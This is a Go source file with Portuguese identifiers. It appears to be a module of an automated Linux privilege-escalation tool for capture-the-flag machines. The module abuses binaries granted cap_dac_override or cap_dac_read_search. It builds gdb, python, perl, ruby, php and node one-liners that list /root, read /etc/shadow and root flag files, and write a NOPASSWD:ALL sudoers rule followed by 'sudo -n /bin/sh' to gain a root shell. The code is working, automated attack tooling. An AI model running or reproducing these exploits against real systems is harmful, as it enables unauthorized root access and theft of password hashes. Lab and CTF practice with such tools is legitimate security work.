package main

import (
	"fmt"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"time"
)

type dacTec struct {
	ler      func(caminho string) []string
	listar   func(dir string) []string
	escrever func(destino, conteudo string) []string
}

var dacPorBin = map[string]dacTec{
	"gdb": {
		ler: func(p string) []string {
			return []string{"-nx", "-q", "-ex", "set pagination off",
				"-ex", fmt.Sprintf("python print(open(%s).read())", aspasPy(p)), "-ex", "quit"}
		},
		listar: func(d string) []string {
			return []string{"-nx", "-q", "-ex", "set pagination off",
				"-ex", fmt.Sprintf("python import os; [print(f) for f in os.listdir(%s)]", aspasPy(d)), "-ex", "quit"}
		},
		escrever: func(d, c string) []string {
			return []string{"-nx", "-q", "-ex", "set pagination off",
				"-ex", fmt.Sprintf("python open(%s,'w').write(%s)", aspasPy(d), aspasPy(c)), "-ex", "quit"}
		},
	},
	"python": {
		ler: func(p string) []string { return []string{"-c", fmt.Sprintf("print(open(%s).read())", aspasPy(p))} },
		listar: func(d string) []string {
			return []string{"-c", fmt.Sprintf("import os;print(os.listdir(%s))", aspasPy(d))}
		},
		escrever: func(d, c string) []string {
			return []string{"-c", fmt.Sprintf("open(%s,'w').write(%s)", aspasPy(d), aspasPy(c))}
		},
	},
	"perl": {
		ler: func(p string) []string { return []string{"-e", fmt.Sprintf("open(F,'<',%s);print<F>", aspasPl(p))} },
		listar: func(d string) []string {
			return []string{"-e", fmt.Sprintf("opendir(D,%s);print join(\"\\n\",readdir(D))", aspasPl(d))}
		},
		escrever: func(d, c string) []string {
			return []string{"-e", fmt.Sprintf("open(F,'>',%s);print F %s", aspasPl(d), aspasPl(c))}
		},
	},
	"ruby": {
		ler:    func(p string) []string { return []string{"-e", fmt.Sprintf("puts File.read(%s)", aspasPy(p))} },
		listar: func(d string) []string { return []string{"-e", fmt.Sprintf("puts Dir.entries(%s)", aspasPy(d))} },
		escrever: func(d, c string) []string {
			return []string{"-e", fmt.Sprintf("File.write(%s,%s)", aspasPy(d), aspasPy(c))}
		},
	},
	"php": {
		ler:    func(p string) []string { return []string{"-r", fmt.Sprintf("echo file_get_contents(%s);", aspasPy(p))} },
		listar: func(d string) []string { return []string{"-r", fmt.Sprintf("print_r(scandir(%s));", aspasPy(d))} },
		escrever: func(d, c string) []string {
			return []string{"-r", fmt.Sprintf("file_put_contents(%s,%s);", aspasPy(d), aspasPy(c))}
		},
	},
	"node": {
		ler: func(p string) []string {
			return []string{"-e", fmt.Sprintf("console.log(require('fs').readFileSync(%s,'utf8'))", aspasPy(p))}
		},
		listar: func(d string) []string {
			return []string{"-e", fmt.Sprintf("console.log(require('fs').readdirSync(%s).join('\\n'))", aspasPy(d))}
		},
		escrever: func(d, c string) []string {
			return []string{"-e", fmt.Sprintf("require('fs').writeFileSync(%s,%s)", aspasPy(d), aspasPy(c))}
		},
	},
}

func aspasPy(s string) string {
	return "'" + strings.NewReplacer(`\`, `\\`, `'`, `\'`, "\n", `\n`).Replace(s) + "'"
}

func aspasPl(s string) string {
	return "'" + strings.NewReplacer(`\`, `\\`, `'`, `\'`).Replace(s) + "'"
}

func dacDoCaminho(caminho string) (string, dacTec, bool) {
	for _, nome := range candidatos(caminho) {
		if t, ok := dacPorBin[nome]; ok {
			return nome, t, true
		}
	}
	return "", dacTec{}, false
}

func capsDAC(caps string) (temDAC, escreve bool) {
	c := strings.ToLower(caps)
	escreve = strings.Contains(c, "cap_dac_override")
	temDAC = escreve || strings.Contains(c, "cap_dac_read_search")
	return temDAC, escreve
}

func cmdsDACParaRelatorio(caminho, caps string) []string {
	nome, tec, ok := dacDoCaminho(caminho)
	if !ok {
		return nil
	}
	_, escreve := capsDAC(caps)
	linha := func(args []string) string {
		partes := []string{caminho}
		for _, a := range args {
			if strings.ContainsAny(a, " ;|&$()<>'\"") {
				partes = append(partes, `"`+strings.ReplaceAll(a, `"`, `\"`)+`"`)
				continue
			}
			partes = append(partes, a)
		}
		return strings.Join(partes, " ")
	}
	out := []string{
		linha(tec.listar("/root")),
		linha(tec.ler("/root/root.txt")),
		linha(tec.ler("/etc/shadow")),
	}
	if escreve {
		out = append(out, "# com cap_dac_override também se ESCREVE: "+
			linha(tec.escrever("/etc/sudoers.d/zz-teste", "SEU_USUARIO ALL=(ALL) NOPASSWD:ALL\n"))+
			" && sudo -n /bin/sh")
	}
	_ = nome
	return out
}

func (e *Escalador) candCapDACEscrita(caminho, caps string, vistos map[string]bool) (candidato, bool) {
	if _, escreve := capsDAC(caps); !escreve {
		return candidato{}, false
	}
	nome, tec, ok := dacDoCaminho(caminho)
	if !ok || tec.escrever == nil {
		return candidato{}, false
	}
	chave := "cap-dac-escrita:" + nome
	if vistos[chave] {
		return candidato{}, false
	}
	vistos[chave] = true
	arq := e.arquivoSudoers()
	args := tec.escrever(arq, e.regraSudoers())
	return candidato{
		vetor: chave,
		desc:  descrever([]string{caminho}, um(args...)) + " && sudo -n " + e.script,
		exec: func() bool {
			if !e.rodarPassos(nil, []string{caminho}, um(args...)) {
				return false
			}
			e.limpar = append(e.limpar, func() { e.removerSudoers(arq) })
			return e.rodarPassos(nil, prefixoSudo(e.c), um(e.script))
		},
	}, true
}

func (c *coletor) lerComDAC(caminho, caps string) {
	temDAC, escreve := capsDAC(caps)
	if !temDAC {
		return
	}
	_, tec, ok := dacDoCaminho(caminho)
	if !ok {
		return
	}
	tipo := "cap_dac_read_search"
	if escreve {
		tipo = "cap_dac_override"
	}

	lista, okLista := rodar(20*time.Second, "", caminho, tec.listar("/root")...)
	if !okLista || strings.TrimSpace(lista) == "" {
		return
	}
	nomes := nomesDaListagem(lista)

	c.add(Achado{
		FType: "privesc-leitura-root", Sev: "high",
		Title: "leitura arbitrária de arquivo por " + tipo + " em " + caminho,
		Detail: "a capability faz o processo ignorar dono, grupo e modo, mas o uid NÃO muda: " +
			"isto sozinho não é shell root. O que ela entrega é o conteúdo — /root contém: " +
			resumirLinha(strings.Join(nomes, " ")),
		Cmds:  cmdsDACParaRelatorio(caminho, caps),
		Alvo:  caminho,
		Fonte: "getcap + " + filepath.Base(caminho),
	})

	for _, nome := range candidatosDeFlag(nomes) {
		p := "/root/" + nome
		out, ok := rodar(20*time.Second, "", caminho, tec.ler(p)...)
		conteudo := strings.TrimSpace(out)
		if !ok || conteudo == "" || strings.Contains(conteudo, "No such file") {
			continue
		}
		if f := reFlagRoot.FindString(conteudo); f != "" {
			c.add(Achado{
				FType: "flag-root", Sev: "crit",
				Title:  "FLAG de root lida por " + tipo + ": " + p,
				Detail: f + " — lida com " + caminho + ", sem shell root e sem escrever no alvo",
				Cmds:   []string{linhaDeComando(caminho, tec.ler(p))},
				Alvo:   p,
				Fonte:  "getcap + " + filepath.Base(caminho),
			})
			continue
		}
		c.add(Achado{
			FType: "loot-root", Sev: "crit",
			Title:  "conteúdo de " + p + " lido via " + tipo,
			Detail: clipTxt(conteudo, 400),
			Cmds:   []string{linhaDeComando(caminho, tec.ler(p))},
			Alvo:   p,
			Fonte:  "getcap + " + filepath.Base(caminho),
		})
	}
}

var reFlagRoot = regexp.MustCompile(`(?i)\b(htb|flag)\{[^}\s]{4,120}\}`)

func nomesDaListagem(s string) []string {
	limpo := strings.NewReplacer("[", " ", "]", " ", "'", " ", `"`, " ", ",", " ", "=>", " ").Replace(s)
	var out []string
	visto := map[string]bool{}
	for _, campo := range strings.Fields(limpo) {
		campo = strings.TrimSpace(campo)
		if campo == "" || campo == "." || campo == ".." || campo == "Array" || campo == "(" || campo == ")" {
			continue
		}
		if _, err := strconv.Atoi(campo); err == nil {
			continue
		}
		if !visto[campo] {
			visto[campo] = true
			out = append(out, campo)
		}
	}
	return out
}

func candidatosDeFlag(nomes []string) []string {
	var provaveis, resto []string
	for _, n := range nomes {
		l := strings.ToLower(n)
		switch {
		case strings.HasSuffix(l, ".txt"), strings.HasSuffix(l, ".flag"),
			strings.Contains(l, "flag"), strings.Contains(l, "proof"):
			provaveis = append(provaveis, n)
		case strings.HasPrefix(l, "."), strings.HasSuffix(l, ".sh"):
		default:
			resto = append(resto, n)
		}
	}
	for _, n := range []string{"root.txt", "flag.txt", "proof.txt"} {
		if !contemStr(provaveis, n) {
			provaveis = append(provaveis, n)
		}
	}
	_ = resto
	if len(provaveis) > 6 {
		provaveis = provaveis[:6]
	}
	return provaveis
}

func contemStr(l []string, s string) bool {
	for _, x := range l {
		if strings.EqualFold(x, s) {
			return true
		}
	}
	return false
}

func linhaDeComando(bin string, args []string) string {
	partes := []string{bin}
	for _, a := range args {
		if strings.ContainsAny(a, " ;|&$()<>'\"") {
			partes = append(partes, `"`+strings.ReplaceAll(a, `"`, `\"`)+`"`)
			continue
		}
		partes = append(partes, a)
	}
	return strings.Join(partes, " ")
}

func resumirLinha(s string) string {
	campos := strings.Fields(strings.ReplaceAll(strings.ReplaceAll(s, "\n", " "), ",", " "))
	if len(campos) > 12 {
		campos = append(campos[:12], "…")
	}
	return strings.Join(campos, " ")
}

func clipTxt(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

func (e *Escalador) colherPorCapability() {
	for _, a := range e.c.achados {
		if a.FType != "privesc-cap" || a.Alvo == "" {
			continue
		}
		if temDAC, _ := capsDAC(a.Detail); !temDAC {
			continue
		}
		e.c.lerComDAC(a.Alvo, a.Detail)
	}
}
